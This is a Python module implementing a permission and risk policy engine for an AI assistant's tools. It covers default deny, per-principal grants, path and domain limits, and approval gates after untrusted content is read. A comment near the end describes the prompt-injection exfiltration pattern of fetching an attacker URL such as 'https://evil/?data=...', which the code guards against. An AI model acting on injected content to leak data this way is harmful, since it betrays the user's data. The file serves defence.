"""Policy Engine (docs/ARCHITECTURE.md, D.8).

Default deny; grants per principal with a maximum auto-approved risk and optional
constraints (paths for files.*, domains for web.fetch); taint: after untrusted content
entered the run, L2+ needs approval and suspicious outgoing URLs too.
"""

from dataclasses import dataclass, field
from enum import StrEnum
from fnmatch import fnmatchcase
from urllib.parse import urlsplit

from coreassistant.tools.spec import Risk, ToolSpec

PATH_ARGS = ("path", "source", "dest")
EXFIL_URL_LEN = 200
EXFIL_QUERY_LEN = 100


class Decision(StrEnum):
    ALLOW = "allow"
    NEEDS_APPROVAL = "needs_approval"
    DENY = "deny"


@dataclass(frozen=True, slots=True)
class Grant:
    tool_pattern: str  # fnmatch over tool ids: "files.*", "web.search"
    max_auto_risk: Risk
    paths: tuple[str, ...] = field(default=())  # e.g. ("notes/*",): files.* only there
    domains: tuple[str, ...] = field(default=())  # e.g. ("*.wikipedia.org",): web.fetch only


@dataclass(frozen=True, slots=True)
class Verdict:
    decision: Decision
    reason: str = ""


DEFAULT_GRANTS: dict[str, list[Grant]] = {
    "secretary": [
        Grant("files.*", Risk.REVERSIBLE),
        Grant("web.*", Risk.READ),
        Grant("python.run", Risk.DRAFT),
        Grant("memory.*", Risk.REVERSIBLE),
        Grant("tasks.*", Risk.DRAFT),
        Grant("automations.*", Risk.REVERSIBLE),
        Grant("research.*", Risk.READ),
        Grant("calendar.*", Risk.REVERSIBLE),
        Grant("mail.*", Risk.REVERSIBLE),  # mail.send is L4: always asks
        Grant("monitors.*", Risk.REVERSIBLE),
        Grant("ha.*", Risk.REVERSIBLE),  # ha.action is L3: always asks
        Grant("health.*", Risk.READ),
        Grant("alarms.*", Risk.REVERSIBLE),
    ],
    # Background automations: read, drafts, own tasks; anything riskier asks the user.
    "automation:*": [
        Grant("web.*", Risk.READ),
        Grant("files.*", Risk.DRAFT),
        Grant("memory.search", Risk.READ),
        Grant("python.run", Risk.DRAFT),
        Grant("tasks.*", Risk.DRAFT),
        Grant("calendar.events", Risk.READ),
        Grant("mail.search", Risk.READ),
        Grant("mail.read", Risk.READ),
        Grant("ha.devices", Risk.READ),
        Grant("ha.history", Risk.READ),
        Grant("health.*", Risk.READ),
    ],
}


def _norm_path(p: str) -> str:
    p = (p or ".").replace("\\", "/").strip()
    while p.startswith("./"):
        p = p[2:]
    return p.lstrip("/") or "."


class Policy:
    def __init__(self, grants: dict[str, list[Grant]] | None = None,
                 disabled: set[str] | None = None):
        self.grants = grants if grants is not None else DEFAULT_GRANTS
        self.disabled = disabled or set()  # tools switched off in the admin panel

    def _grants_for(self, principal: str) -> list[Grant]:
        """Exact principal key, plus wildcard keys such as "automation:*"."""
        out = list(self.grants.get(principal, []))
        for key, gs in self.grants.items():
            if key != principal and "*" in key and fnmatchcase(principal, key):
                out.extend(gs)
        return out

    def _grant(self, principal: str, tool_id: str) -> Grant | None:
        best = None
        for g in self._grants_for(principal):
            if fnmatchcase(tool_id, g.tool_pattern) and (best is None
                                                          or g.max_auto_risk > best.max_auto_risk):
                best = g
        return best

    def toolset_for(self, principal: str, specs: list[ToolSpec]) -> list[str]:
        """Tool ids the principal may see. Tools without a grant are not shown at all."""
        return [s.id for s in specs
                if s.id not in self.disabled and self._grant(principal, s.id) is not None]

    def evaluate(self, principal: str, spec: ToolSpec, *, tainted: bool,
                 args: dict | None = None) -> Verdict:
        if spec.id in self.disabled:
            return Verdict(Decision.DENY, "инструмент отключён администратором")
        grant = self._grant(principal, spec.id)
        if grant is None:
            return Verdict(Decision.DENY, "нет разрешения на этот инструмент")
        if spec.risk >= Risk.FORBIDDEN_AUTONOMOUS:
            return Verdict(Decision.NEEDS_APPROVAL, "действие уровня L4")
        if spec.risk > grant.max_auto_risk:
            return Verdict(Decision.NEEDS_APPROVAL, f"уровень риска L{int(spec.risk)}")
        args = args or {}
        if grant.paths and spec.id.startswith("files."):
            for key in PATH_ARGS:
                if key in args:
                    p = _norm_path(str(args[key]))
                    if not any(fnmatchcase(p, pat) for pat in grant.paths):
                        return Verdict(Decision.NEEDS_APPROVAL,
                                       f"путь «{p}» вне разрешённых: {', '.join(grant.paths)}")
        url = str(args.get("url", "")) if spec.id == "web.fetch" else ""
        if url and grant.domains:
            host = (urlsplit(url).hostname or "").lower()
            if not any(fnmatchcase(host, d.lower()) for d in grant.domains):
                return Verdict(Decision.NEEDS_APPROVAL,
                               f"сайт «{host}» вне разрешённых: {', '.join(grant.domains)}")
        if tainted and spec.risk >= Risk.REVERSIBLE:
            return Verdict(Decision.NEEDS_APPROVAL,
                           "в ходе обработан недоверенный контент (веб/документы)")
        if tainted and url:
            parts = urlsplit(url)
            if len(url) > EXFIL_URL_LEN or len(parts.query) > EXFIL_QUERY_LEN:
                # After reading untrusted content, a long URL is the classic way to
                # smuggle data out (prompt injection -> fetch https://evil/?data=...).
                return Verdict(Decision.NEEDS_APPROVAL,
                               "длинный адрес после недоверенного контента: возможна утечка данных")
        return Verdict(Decision.ALLOW)
